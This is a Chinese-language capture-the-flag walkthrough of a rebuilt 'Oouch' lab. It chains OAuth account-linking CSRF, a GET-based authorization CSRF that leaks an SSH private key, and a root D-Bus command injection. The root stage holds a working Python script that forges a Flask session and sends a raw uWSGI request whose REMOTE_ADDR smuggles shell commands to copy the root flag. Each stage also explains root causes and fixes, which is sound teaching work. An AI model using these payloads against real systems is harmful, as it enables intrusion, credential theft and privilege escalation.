# Oouch — 完整题解

<!-- TTP-WRITEUP:COMMON:BEGIN -->
## 环境、入口与复现边界

Oouch 的公开入口由匿名 FTP、SSH 和两个 Web 应用组成。FTP 的项目说明把应用分成 Flask Consumer 与 Django Authorization Server；两个 Web 应用分别通过独立端口提供服务：

| 服务 | 端口 | 用途 |
|---|---:|---|
| FTP | 21/tcp | 匿名读取项目说明 |
| SSH | 22/tcp | 公开用户 qtc |
| Consumer | 5000/tcp | Flask 成员门户 |
| Authorization | 8000/tcp | Django OAuth2 授权服务 |
| 内部 SSH | 127.0.0.1:2222 | 重建环境中的 qtc-app |

先通过目标 IP 访问 Consumer：`http://<靶机IP>:5000/`。此时不需要预先配置虚拟主机名；两个 Web 应用分别监听不同端口。后续在 OAuth 账户连接流程中，浏览器的重定向响应会暴露实际使用的主机名，发现后再添加本地解析。

匿名 FTP 只提供架构线索，不直接给出凭据。用 curl 读取项目说明：

~~~bash
$ curl --fail --user 'anonymous:anonymous' ftp://<靶机IP>/project.txt
Flask -> Consumer
Django -> Authorization Server
~~~

### 复现与原题的差异

原题的公开资料显示：两个应用和两个数据库分别运行在多个 Docker 容器中，D-Bus 特权服务位于宿主机。本 Lab 按当前单 Docker Target 约束进行了明确的边界适配：

- 两个 Web 应用、数据库、FTP、两个 SSH 服务和私有 D-Bus 均在同一个目标容器内运行；Consumer 与 Authorization 仍使用独立数据库 schema 和数据库用户。
- 原题中 qtc 到 Consumer 容器的第二次 SSH 跳转，改为 qtc 使用自己的第二把私钥连接本机回环地址 `127.0.0.1:2222` 上的 qtc-app。它保留独立 Unix 身份与文件权限边界，但不是第二个网络命名空间。
- D-Bus daemon 与 root-owned C 服务运行在目标容器内部。最终权限是**目标容器 UID 0**，不是 Worker 宿主机 root；没有挂载宿主机 D-Bus、Docker Socket 或宿主机目录，也不授予 NET_ADMIN。
- 管理员 URL 访问器使用独立的 HTTP 会话模拟管理员访问行为；不执行任意页面 JavaScript。两个 CSRF 路径只依赖真实的 HTTP 回调与会话 Cookie。
- Consumer 依赖版本依据公开独立 Writeup 中复现的原始 requirements；Django 2.2.28 与 Django OAuth Toolkit 1.2.0 是兼容性重建选择，不声称是原题已确认版本。vsftpd 与数据库版本同样以本镜像实际安装版本为准。

原题完整应用源码未找到可确认的公开上游仓库。本实现据作者公开 Writeup、独立 Writeup 和可确认的组件版本重建目标特定业务；没有复制不明来源的整套网站模板或第三方应用源码。

参考资料：
- [原题作者：Hack The Box — Oouch Writeup](https://herolab.usd.de/hack-the-box-oouch-writeup/)
- [独立复现：Oouch Writeup](https://zweilosec.github.io/posts/oouch/)
- [D-Bus 枚举与命令注入背景](https://desecurity.github.io/hacktricks/linux-hardening/privilege-escalation/d-bus-enumeration-and-command-injection-privilege-escalation.html)
<!-- TTP-WRITEUP:COMMON:END -->

<!-- TTP-WRITEUP:STAGE:BEGIN web-flag -->
## 第一阶段：Web Flag

### 目标与前置条件

目标是取得 Consumer 管理员资料区的访问权限。初始状态下，玩家只有普通 Consumer 账户和自己注册的 Authorization 账户；这两个身份并不会自动关联。关键在于 Consumer 的“连接外部账户”回调没有把 OAuth `state` 与发起请求的浏览器会话绑定。

### 侦察与发现

通过 `http://<靶机IP>:5000/` 访问 Consumer，注册并登录一个普通账户。Web 阶段直接从已提供的站点入口开始，不需要先枚举其他服务。

在个人资料页打开 OAuth Connections，点击 Connect account。浏览器会收到来自 Consumer 的重定向响应。检查该响应的 `Location` Header：授权服务的主机名会出现在目标 URL 中，`redirect_uri` 参数则会暴露 Consumer 的回调主机名。当前重建环境使用 `auth.oouch.test:8000` 和 `consumer.oouch.test:5000`。这些名称应由玩家从实际请求中发现，而不是在初始 Challenge 正文中预先给出。

将发现的两个名称映射到靶机 IP：

~~~bash
$ printf '%s consumer.oouch.test auth.oouch.test\n' '<靶机IP>' | sudo tee -a /etc/hosts
~~~

配置完成后，使用对应主机名重新访问两个应用，并注册一个自己控制的 Authorization 账户。随后再次启动 Consumer 的外部账户连接流程；浏览器会跳转到 Authorization 的授权页面。完成授权后，Consumer 会收到类似下面的回调：

~~~text
http://consumer.oouch.test:5000/oauth/connect/token?code=<一次性授权码>&state=<随机状态>
~~~

不要让自己的浏览器先完成这个回调。授权码应当保持未使用，因为它稍后要由管理员访问器在 qtc 的 Consumer 会话中提交。

### 利用过程与 Flag 验证

将完整回调 URL 作为普通消息提交到 Consumer 的 Contact 表单。管理员访问器会从消息中提取 URL，并使用已经登录为 qtc 的 Consumer 会话访问它。由于回调处理函数只检查授权码是否存在，没有验证 `state` 是否属于当前浏览器会话，授权码最终被绑定到 qtc 的本地 Consumer 账户。

攻击者随后在 Consumer 选择 OAuth 登录，使用自己控制的 Authorization 身份完成正常授权。Authorization 返回的身份现在对应 qtc 的本地 Consumer 账户，因此登录后的会话拥有管理员权限。打开 Documents 页面即可读取管理员资料区中的 Web Flag。

CI 对这条路径进行了端到端验证：普通 Consumer 与 Authorization 账户注册、回调提交、管理员会话访问、qtc 账户关联、OAuth 登录以及 Documents 页面访问均成功；Web Flag 从页面内容中核对，但不会把真实 Flag 值写入日志。

### 原理与漏洞根因

OAuth `state` 的作用不是装饰性参数。客户端在发起授权时生成不可预测的状态值，并在回调时与最初发起请求的会话进行比较，用于防止攻击者把自己控制的授权结果注入另一个用户的浏览器。

这里的 Consumer 回调只拿授权码向 Authorization 换取身份资料，随后直接修改 `current_user.oauth_username`。它没有验证回调属于当前用户最初发起的连接操作。因此，攻击者可以把自己账户的有效授权码交给管理员访问器，让管理员会话替攻击者完成账户关联。这是 OAuth 账户关联场景中的 CSRF，而不是密码破解或 OAuth 令牌伪造。

### 防护与修复

- 在连接流程开始时生成高熵 `state`，保存在发起用户的服务端会话中；回调时进行常量时间比较，并在成功后立即销毁。
- 账户关联应要求用户在当前会话中明确确认将哪个外部身份绑定到哪个本地账户；不要仅凭有效授权码修改账户关系。
- 管理员访问器应限制可访问的主机与路径，隔离管理员 Cookie，并避免访问用户提交的任意 URL。
- 对已发生的异常关联应提供审计日志、撤销和重新授权机制。
<!-- TTP-WRITEUP:STAGE:END web-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN user-flag -->
## 第二阶段：User Flag

### 目标与前置条件

本阶段以前一阶段获得的 qtc Consumer 管理员会话和 Documents 资料为前提。目标是从 Authorization 服务中取得 qtc 的 SSH 访问材料，并通过公开 SSH 服务读取用户 Flag。

### 侦察与发现

管理员 Documents 中包含开发者应用注册凭据、OAuth 说明，以及 Authorization 资源接口的线索。使用开发者凭据访问：

~~~text
http://auth.oouch.test:8000/oauth/applications/register/
~~~

该注册页面通过 HTTP Basic Authentication 识别开发者账户。创建一个 Confidential OAuth Client，授权类型选择 Authorization Code，并将 Redirect URI 设置为自己控制的回调地址。注册过程本身使用正常的表单与 Django CSRF Token。

### 利用过程与 Flag 验证

准备好客户端后，构造 Authorization 请求，并将最终授权动作放在 GET 查询参数中：

~~~text
http://auth.oouch.test:8000/oauth/authorize/?client_id=<客户端ID>&response_type=code&redirect_uri=<你的回调地址>&scope=read&state=<随机值>&allow=Authorize
~~~

把该 URL 作为消息提交给 Consumer 的 Contact 表单。管理员访问器使用已登录为 qtc 的 Authorization 会话访问该 URL。自定义授权视图在 GET 请求中看到 `allow=Authorize` 后，直接创建授权响应，没有要求用户通过带 CSRF Token 的 POST 表单确认。授权码因此被发送到攻击者注册的 Redirect URI。

使用该授权码和客户端凭据向 `/oauth/token/` 发起 Authorization Code 交换，再携带返回的 Bearer Token 请求：

~~~bash
$ curl --user '<客户端ID>:<客户端密钥>' \
  --data 'grant_type=authorization_code' \
  --data 'code=<授权码>' \
  --data 'redirect_uri=<注册时的回调地址>' \
  http://auth.oouch.test:8000/oauth/token/
~~~

将响应中的 `access_token` 用于资源请求：

~~~bash
$ curl --header 'Authorization: Bearer <access_token>' \
  http://auth.oouch.test:8000/api/get_ssh/
~~~

也可以把请求写成原始 HTTP：

~~~http
GET /api/get_ssh/ HTTP/1.1
Host: auth.oouch.test:8000
Authorization: Bearer <access_token>
~~~

资源接口返回当前授权用户的 SSH 连接资料，其中包含 qtc 的私钥。将私钥保存到本地并限制文件权限，然后登录公开 SSH：

~~~bash
$ chmod 600 qtc_id_rsa
$ ssh -i qtc_id_rsa qtc@<靶机IP>
$ cat /home/qtc/user.txt
<User Flag>
~~~

登录后，qtc 可以读取自己的用户 Flag。CI 使用从真实 OAuth API 返回的私钥完成 SSH 公钥认证，并通过 SSH 命令读取用户 Flag，与版本 Manifest 比较；不会通过容器内直接读取用户文件冒充玩家路径。

### 原理与漏洞根因

Authorization Server 的授权端点本质上会改变授权状态。把最终的 `allow=Authorize` 操作放在 GET 请求中，意味着管理员只要访问一个 URL 就可能完成授权。GET 应当是安全、幂等的读取操作；它不应直接完成用户授权、修改权限或签发攻击者指定的授权结果。

本重建视图在 GET 请求中调用 OAuth Toolkit 的授权响应创建函数，绕过了原本表单 POST 所依赖的 CSRF 防护。管理员访问器的认证会话使这次 GET 请求拥有 qtc 的授权上下文。之后 `/api/get_ssh/` 又把 SSH 私钥作为普通资源字段返回，令一个具有 `read` scope 的令牌获得了不必要的长期访问凭据。

### 防护与修复

- 授权确认必须使用 POST，并验证 Django CSRF Token；GET 只负责展示授权页面。
- 绑定 OAuth `state`，对回调、客户端、用户会话和 Redirect URI 进行严格关联；Redirect URI 必须精确匹配注册值。
- 使用最小 scope。普通用户资料读取不应隐含 SSH 私钥读取权限。
- 不应把 SSH 私钥存入可通过通用用户资源 API 读取的 Profile；如确实需要密钥管理，应使用独立密钥服务和短期、可撤销的凭据。
- 对已泄露的 SSH 密钥进行轮换，并审计授权码、令牌和密钥访问记录。
<!-- TTP-WRITEUP:STAGE:END user-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN root-flag -->
## 第三阶段：Root Flag

### 目标与前置条件

本阶段需要已经取得 qtc 的 SSH 会话和用户 Flag。目标是继续进入 Consumer 应用身份 qtc-app，利用应用与特权 D-Bus 服务之间的信任边界，最终在目标容器内取得 UID 0。

### 第二次 SSH 身份切换

qtc 的家目录中还有一把不同的私钥：

~~~bash
$ ls -l ~/.ssh/
-rw------- 1 qtc qtc ... authorized_keys
-r-------- 1 qtc qtc ... id_rsa
-rw-r--r-- 1 qtc qtc ... id_rsa.pub
~~~

这把私钥对应 qtc-app。连接只监听本机回环地址的第二个 SSH 服务：

~~~bash
$ ssh -i ~/.ssh/id_rsa -p 2222 qtc-app@127.0.0.1
~~~

这一步切换的是 Unix 用户身份。qtc-app 不是 root，也不能直接调用受 D-Bus 策略保护的特权方法。

### uWSGI 与 Flask 会话边界

qtc-app 可以读取 `/code/oouch/routes.py`，它是 Consumer 应用源码的链接。源码暴露了 Flask 的 `SECRET_KEY`，并显示 Consumer 的 uWSGI Unix Socket 位于：

~~~text
/tmp/uwsgi.socket
~~~

该 Socket 被配置为 `0666`，因此 qtc-app 可以向它发送原始 uWSGI 请求。实际 Flask worker 以 www-data 身份运行。Contact 路由要求登录会话和 Flask-WTF CSRF Token，但由于签名密钥暴露，qtc-app 可以按 Flask 的真实签名机制构造 qtc 会话 Cookie，并生成有效 CSRF Token。

uWSGI 请求需要携带以下关键 WSGI 环境字段：

~~~text
PATH_INFO=/contact
REQUEST_METHOD=POST
HTTP_COOKIE=session=<伪造的 qtc 会话>
CONTENT_TYPE=application/x-www-form-urlencoded
DOCUMENT_BODY=csrf_token=<有效令牌>&textfield=<触发过滤器的内容>
REMOTE_ADDR=<攻击者控制的字符串>
~~~

uWSGI Socket 接收的是 uWSGI 二进制协议包，不是普通 HTTP 请求。客户端把这些环境变量按 uWSGI 协议编码后，通过 Unix Socket 发送请求。这样请求会进入真实 Flask `/contact` 路由；不是直接调用 Python 函数，也不是直接以 qtc-app 身份访问 D-Bus。

### D-Bus 命令注入与 Flag 验证

Contact 路由检测到可疑输入后，从 WSGI 环境中读取 `REMOTE_ADDR`，然后调用系统总线上的：

| 字段 | 值 |
|---|---|
| Bus name | `htb.oouch.Block` |
| Object path | `/htb/oouch/Block` |
| Interface | `htb.oouch.Block` |
| Method | `Block(string)` |

D-Bus 策略允许 www-data 向该服务发送消息，但拒绝 qtc-app 直接调用。目标 C 服务以 root 运行，并把收到的字符串拼接进：

~~~c
iptables -A PREROUTING -s <client-address> -t mangle -j DROP
~~~

随后通过 `system()` 执行命令。由于传入字符串没有经过 IP 地址解析或安全转义，攻击者可以在所谓的客户端地址中加入 Shell 控制符，令后续命令在服务进程的 root 权限下执行。

在当前隔离环境中，容器没有 NET_ADMIN，因此原始 iptables 规则不能修改容器网络规则；但这不影响 Shell 对输入字符串的解释。工程验收通过同一条真实 Flask → D-Bus → C 服务调用路径创建 root-owned 证明文件，并将 Root Flag 复制到 qtc-app 可读取的临时位置。随后通过 SSH 双跳读取该副本，并与版本 Manifest 比较。目标容器中的 `/root/root.txt` 始终保持 `root:root`、`0400`，qtc 与 qtc-app 均不能直接读取。

### 构造 uWSGI 请求

先从源码中读取 Flask `SECRET_KEY`，并使用 Flask 自身的签名接口生成 qtc 会话 Cookie 与有效的 Flask-WTF CSRF Token。qtc 在初始化数据库时首先创建，因此其本地用户 ID 为 1。Flask-Login 0.4.1 使用 `user_id` 会话字段；使用源码中暴露的 Flask `SECRET_KEY` 对该会话签名后，Worker 会按正常的 Flask-Login 用户加载流程识别 qtc。以下脚本通过真实 Unix Socket 发送 uWSGI 二进制协议请求；它没有直接调用 Flask 函数，也没有直接调用 D-Bus：

~~~bash
$ PYTHONPATH=/install/lib/python3.6/site-packages:/opt/oouch/consumer python - <<'PY'
import socket
import struct
from urllib.parse import urlencode

from app import app
from flask import session
from flask.sessions import SecureCookieSessionInterface
from flask_wtf.csrf import generate_csrf


def pack_uwsgi(values):
    payload = b""
    for key, value in values.items():
        key_bytes = key.encode("utf-8")
        value_bytes = value.encode("utf-8")
        payload += struct.pack("<H", len(key_bytes)) + key_bytes
        payload += struct.pack("<H", len(value_bytes)) + value_bytes
    return struct.pack("<BHB", 0, len(payload), 0) + payload


with app.test_request_context("/contact", method="POST"):
    session["user_id"] = "1"
    session["_fresh"] = True
    csrf_token = generate_csrf()
    serializer = SecureCookieSessionInterface().get_signing_serializer(app)
    cookie = serializer.dumps(dict(session))

body = urlencode({
    "csrf_token": csrf_token,
    "textfield": "<script>blocked</script>",
}).encode("utf-8")

injected_address = (
    "198.51.100.10; cat /root/root.txt > /tmp/oouch-root-flag; "
    "chmod 0644 /tmp/oouch-root-flag; #"
)

values = {
    "SERVER_PROTOCOL": "HTTP/1.1",
    "PATH_INFO": "/contact",
    "REQUEST_METHOD": "POST",
    "REQUEST_URI": "/contact",
    "DOCUMENT_BODY": body.decode("ascii"),
    "HTTP_HOST": "consumer.oouch.test:5000",
    "CONTENT_LENGTH": str(len(body)),
    "CONTENT_TYPE": "application/x-www-form-urlencoded",
    "HTTP_COOKIE": "session=" + cookie,
    "SERVER_NAME": "consumer.oouch.test",
    "SERVER_PORT": "5000",
    "REMOTE_ADDR": injected_address,
}

with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as client:
    client.settimeout(5)
    client.connect("/tmp/uwsgi.socket")
    client.sendall(pack_uwsgi(values) + body)
    response = b""
    try:
        while True:
            chunk = client.recv(4096)
            if not chunk:
                break
            response += chunk
    except socket.timeout:
        pass

if b"200 OK" not in response or b"Hacking Attempt Detected" not in response:
    raise SystemExit("The forged request did not reach the suspicious-input handler")
print("PASS: forged qtc session reached the real Flask contact handler")
PY
~~~

请求到达 Flask 后，`textfield` 中的 `script` 触发过滤分支。应用以 www-data 身份读取 WSGI 的 `REMOTE_ADDR`，并把它传给 root-owned D-Bus 服务。Shell 将分号后的命令作为独立命令执行，`#` 则注释掉原始 iptables 命令剩余部分。

随后在 qtc-app 会话中读取由 root 命令创建的临时副本：

~~~bash
$ stat -c '%u %a %n' /tmp/oouch-root-flag
0 644 /tmp/oouch-root-flag
$ cat /tmp/oouch-root-flag
<Root Flag>
~~~

`0 644` 证明副本由目标容器 UID 0 创建并被显式设置为可读。原始 `/root/root.txt` 仍保持 root-only 权限；qtc-app 只能读取注入命令生成的副本。

### 原理与漏洞根因

这一阶段串联了三个不同的信任边界：

1. **uWSGI Socket 的本地访问控制**：Unix Socket 的文件权限决定哪些本地用户可以向应用 Worker 提交请求。设置为 `0666` 等于允许所有本地用户构造 WSGI 请求。
2. **Flask 会话签名与 CSRF**：签名 Cookie 不是加密数据。拿到 Flask `SECRET_KEY` 的人可以生成应用认可的会话内容；CSRF Token 也依赖应用密钥与会话状态。因而“路由要求登录和 CSRF”并不能弥补密钥泄露。
3. **D-Bus 到 Shell 的权限提升**：D-Bus 本身只是 IPC 机制，真正的问题是一个 root 服务把低权限调用者提供的字符串拼接进 Shell 命令。www-data 虽然不能直接成为 root，但它可以把攻击者控制的数据送入 root 的 `system()` 调用。

这里的命令执行边界只存在于目标容器内部。没有宿主机 D-Bus Socket、Docker Socket 或特权容器；不能把目标容器 UID 0 描述为 Worker 宿主机 root。

### 防护与修复

- uWSGI Socket 不应对所有本地用户开放。将其限制为反向代理和应用服务所需的专用用户/组，例如 `0660`，并确保 qtc-app 不属于该组。
- 不要把 Flask `SECRET_KEY` 放在低权限用户可读的源码中；使用强随机密钥、受保护的 Secret 注入，并在泄露后轮换。会话中只保存必要身份信息。
- 对 Contact 路由的可疑输入检测与网络地址处理分离。客户端地址应由可信代理明确设置，并使用 `inet_pton` 等函数验证为合法 IPv4/IPv6 地址。
- 特权服务不要调用 `system()` 执行由外部输入拼接的命令。优先使用安全 API；若必须启动程序，使用不经过 Shell 的参数数组接口，并对每个参数进行严格验证。
- D-Bus policy 应限制调用者、接口和方法；特权服务还应在自身逻辑中验证调用者身份和参数，不把 IPC 权限策略当成输入验证。
- 将管理员服务、应用进程和用户 Shell 分离到独立的最小权限容器/命名空间；避免把宿主机管理接口暴露给可被玩家控制的目标。

<!-- TTP-WRITEUP:STAGE:END root-flag -->

## 全链回顾与复现说明

完整链条不是一个单独的“RCE”漏洞，而是账户关联 CSRF、授权确认 CSRF、敏感 OAuth 资源暴露、第二次 SSH 身份切换、过度开放的 uWSGI Socket、可伪造的 Flask 会话，以及 root D-Bus 服务中的 Shell 命令注入共同组成的权限链。修复时应逐个切断这些边界，而不是只在 Contact 表单上增加一个字符串过滤器。

实际 E2E 结果： [Oouch Lab build and privilege-boundary acceptance — Run #85](https://github.com/10010100111000/AttackBoxModule/actions/runs/47752519387)。该工作流验证了镜像构建、普通服务与 FTP、OAuth 两阶段流程、SSH 双跳、uWSGI/D-Bus 调用、目标容器 Root Flag 读取和隔离配置。CI 的测试脚本只在临时验收容器中复制，不包含在正式目标镜像中。
